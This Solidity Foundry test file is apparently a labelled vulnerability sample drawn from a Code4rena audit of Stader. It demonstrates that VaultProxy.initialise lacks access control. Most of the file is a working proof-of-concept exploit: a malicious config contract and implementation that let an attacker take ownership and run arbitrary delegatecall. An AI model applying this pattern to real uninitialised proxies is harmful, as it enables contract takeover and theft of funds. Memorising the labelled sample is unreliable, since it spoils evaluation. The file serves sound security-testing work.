// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-06-stader__H1
// Bug: VaultProxy.initialise has no access control, allowing anyone to initialize an uninitialized VaultProxy
// with a malicious staderConfig and take over owner + delegatecall implementation.
// Test: An unauthorized attacker calls VaultProxy.initialise with a malicious StaderConfig, becomes owner,
// and executes arbitrary delegatecall via fallback.
pragma solidity 0.8.16;

import "forge-std/Test.sol";
import {VaultProxy} from "../../contracts/code4rena/2023-06-stader/H1_VaultProxy/VaultProxy.sol";

contract MaliciousImpl {
    // Matches VaultProxy storage layout: slot 0 packs vaultSettleStatus, isValidatorWithdrawalVault, isInitialized, poolId
    uint256 public slot0;
    uint256 public id;

    function pwn(uint256 newId) external {
        id = newId;
    }
}

contract MaliciousStaderConfig {
    address public admin;
    address public impl;

    constructor(address _admin, address _impl) {
        admin = _admin;
        impl = _impl;
    }

    function getAdmin() external view returns (address) {
        return admin;
    }

    function getValidatorWithdrawalVaultImplementation() external view returns (address) {
        return impl;
    }
}

contract VaultProxy_poc is Test {
    VaultProxy vaultProxy;
    MaliciousImpl maliciousImpl;
    MaliciousStaderConfig maliciousConfig;

    address attacker = makeAddr("attacker");

    function setUp() public {
        vaultProxy = new VaultProxy();
        maliciousImpl = new MaliciousImpl();
        maliciousConfig = new MaliciousStaderConfig(attacker, address(maliciousImpl));
    }

    function test_initialise_hijacksOwnerAndDelegatecall() public {
        assertEq(vaultProxy.owner(), address(0));
        assertFalse(vaultProxy.isInitialized());

        vm.startPrank(attacker);
        vaultProxy.initialise(true, 1, 1, address(maliciousConfig));
        (bool ok,) = address(vaultProxy).call(abi.encodeWithSelector(MaliciousImpl.pwn.selector, 999));
        assertTrue(ok);
        vm.stopPrank();

        assertTrue(vaultProxy.isInitialized());
        assertEq(vaultProxy.owner(), attacker);
        assertEq(address(vaultProxy.staderConfig()), address(maliciousConfig));
        assertEq(vaultProxy.id(), 999);
    }
}
